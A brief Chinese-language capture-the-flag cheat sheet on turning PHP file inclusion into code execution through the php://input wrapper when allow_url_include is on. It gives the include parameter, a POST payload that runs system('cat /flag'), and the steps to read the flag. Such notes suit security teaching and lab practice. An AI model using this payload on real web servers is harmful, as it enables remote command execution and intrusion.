# php://input

- **原理**：`php://input` 可以读取原始 POST 请求体，配合文件包含会把 POST 内容当作 PHP 文件执行；常用于无上传点的代码执行。
- **条件**：`allow_url_include=On`。
- **用法**：
  - 包含参数：`?file=php://input`
  - POST body 写 PHP 代码：`<?php system('cat /flag'); ?>`
- **步骤**：
  1. 确认包含点可用且开启 `allow_url_include`；
  2. 用 `php://input` 作为被包含文件；
  3. POST 体提交一句话 / 命令执行代码；
  4. 执行后读取 flag。
- **Flag**：`________`
